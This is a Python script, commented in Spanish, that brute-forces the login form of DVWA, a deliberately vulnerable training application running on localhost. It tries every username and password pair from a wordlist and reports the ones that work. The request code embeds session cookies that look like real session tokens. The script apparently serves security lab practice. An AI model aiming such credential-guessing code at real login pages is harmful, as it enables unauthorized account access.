import requests
import itertools
from urllib.parse import urlencode

def cargar_diccionario(archivo):
    try:
        with open(archivo, 'r', encoding='utf-8') as f:
            palabras = [linea.strip() for linea in f if linea.strip()]
            return list(dict.fromkeys(palabras))  # Elimina duplicados manteniendo orden
    except FileNotFoundError:
        print(f"error: no se encontró el archivo {archivo}")
        return []

def probar_credenciales(username, password, cookies, session):
    url = f"http://localhost:4280/vulnerabilities/brute/?{urlencode({'username': username, 'password': password, 'Login': 'Login'})}"
    
    try:
        response = session.get(url, cookies=cookies, timeout=10)
        return "Welcome to the password protected area" in response.text or "incorrect" not in response.text.lower()
    except requests.RequestException:
        return False

def fuerza_bruta():
    cookies = {
        '_ga': 'GA1.1.1410360362.1746046927',
        '_ga_P3V0XN50G9': 'GS2.1.s1758137194$o3$g1$t1758144968$j25$l0$h0',
        '_ga_QDXDSM4W55': 'GS1.1.1746312506.2.0.1746312506.0.0.0',
        'ajs_anonymous_id': '0a0542f1e43349878770c21154d1c234',
        'csrftoken': 'q6K1RZpHxYMKz7wsuE0mjQ2vE6xDuAl9',
        'PHPSESSID': '48245c1aeeafb09ffe54d5f569dd0827',
        'security': 'low'
    }
    
    diccionario = cargar_diccionario('diccionario.txt')
    if not diccionario:
        return
    
    print(f"diccionario cargado con {len(diccionario)} palabras únicas")
    print("iniciando ataque de fuerza bruta...")
    print(f"probando {len(diccionario)} usuarios x {len(diccionario)} contraseñas = {len(diccionario)**2} combinaciones")
    
    session = requests.Session()
    intentos = 0
    encontrados = []
    
    for username in diccionario:
        print(f"\nprobando usuario: {username}")
        for password in diccionario:
            intentos += 1
            print(f"  intento {intentos}: {username} / {password}", end=" ... ")
            
            if probar_credenciales(username, password, cookies, session):
                print("\033[92méxito!\033[0m")
                print(f"\033[92musuario: {username}\033[0m")
                print(f"\033[92mcontraseña: {password}\033[0m")
                encontrados.append((username, password))
            else:
                print("falló")
    
    if encontrados:
        print(f"\n\033[92mse encontraron {len(encontrados)} credenciales válidas:\033[0m")
        for user, pwd in encontrados:
            print(f"\033[92m{user} / {pwd}\033[0m")
    else:
        print(f"\nno se encontraron credenciales válidas después de {intentos} intentos")

if __name__ == "__main__":
    print("ataque de fuerza bruta dvwa")
    
    if input("¿deseas continuar? (s/n): ").lower() == 's':
        fuerza_bruta()
    else:
        print("operación cancelada")